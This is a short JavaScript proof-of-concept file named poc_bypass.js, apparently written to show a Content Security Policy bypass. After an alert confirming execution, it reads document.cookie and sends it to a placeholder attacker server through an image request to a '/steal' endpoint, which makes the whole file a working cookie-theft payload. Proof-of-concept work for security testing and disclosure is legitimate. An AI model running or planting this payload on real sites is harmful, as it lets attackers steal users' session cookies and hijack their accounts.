// poc_bypass.js
(function() {
    // 1. Visibly confirm successful execution and domain
    alert('CSP Bypass Confirmed! Loaded from: ' + document.currentScript.src + ' on domain: ' + document.domain);

    // 2. Exfiltrate a session cookie (High-impact payload example)
    var exfiltration_url = 'https://[YOUR_SERVER_FOR_LOGS]/steal?c=' + encodeURIComponent(document.cookie);
    new Image().src = exfiltration_url; 
})();